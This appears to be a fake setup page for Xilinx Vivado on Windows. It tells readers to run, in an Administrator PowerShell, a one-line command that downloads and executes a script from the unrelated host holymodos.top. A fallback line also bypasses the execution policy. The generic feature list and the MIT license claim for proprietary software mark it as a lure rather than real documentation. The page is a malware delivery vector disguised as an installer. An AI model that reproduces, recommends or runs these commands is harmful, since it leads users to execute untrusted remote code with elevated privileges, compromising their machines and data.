# Xilinx Vivado Windows Setup Notes

**Download:** [Get Windows installer →]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Xilinx Vivado features on Windows desktop
- Install and configure Xilinx Vivado for daily use
- Import, edit, and export with Xilinx Vivado tools
- Tune settings and profiles inside Xilinx Vivado
- Integrate Xilinx Vivado into your existing workflow

## License

MIT. See `LICENSE.txt`.
